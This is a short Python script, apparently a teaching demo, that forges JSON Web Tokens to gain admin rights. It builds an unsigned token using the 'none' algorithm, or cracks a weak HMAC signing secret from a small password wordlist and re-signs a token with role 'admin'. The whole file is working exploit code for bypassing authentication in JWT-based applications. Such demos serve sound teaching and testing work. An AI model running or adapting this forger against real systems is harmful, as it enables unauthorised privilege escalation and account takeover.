#!/usr/bin/env python3
"""Demo 1 forge helper: alg:none token, or crack weak secret and forge admin token."""

import base64
import hashlib
import hmac
import json
import sys

CANDIDATES = ["password", "123456", "secret", "admin", "jwt", "qwerty", "letmein"]


def b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64json(value: dict) -> str:
    return b64(json.dumps(value, separators=(",", ":")).encode())


def sign(signing_input: str, secret: str) -> str:
    digest = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return b64(digest)


def forge_none() -> str:
    return f"{b64json({'alg': 'none', 'typ': 'JWT'})}.{b64json({'username': 'student', 'role': 'admin'})}."


def crack_secret(token: str) -> str:
    header, payload, signature = token.strip().split(".")
    signing_input = f"{header}.{payload}"
    for candidate in CANDIDATES:
        if hmac.compare_digest(sign(signing_input, candidate), signature):
            return candidate
    raise SystemExit("weak secret not found")


def forge_weak(secret: str) -> str:
    header = b64json({"alg": "HS256", "typ": "JWT"})
    payload = b64json({"username": "student", "role": "admin", "exp": 1})
    signing_input = f"{header}.{payload}"
    return f"{signing_input}.{sign(signing_input, secret)}"


def main() -> None:
    if len(sys.argv) != 2:
        print(f"usage: python3 {sys.argv[0]} none", file=sys.stderr)
        print(f"       python3 {sys.argv[0]} <student-jwt>", file=sys.stderr)
        sys.exit(2)

    if sys.argv[1] == "none":
        print(forge_none())
        return

    secret = crack_secret(sys.argv[1])
    print(f"recovered secret: {secret}", file=sys.stderr)
    print(forge_weak(secret))


if __name__ == "__main__":
    main()
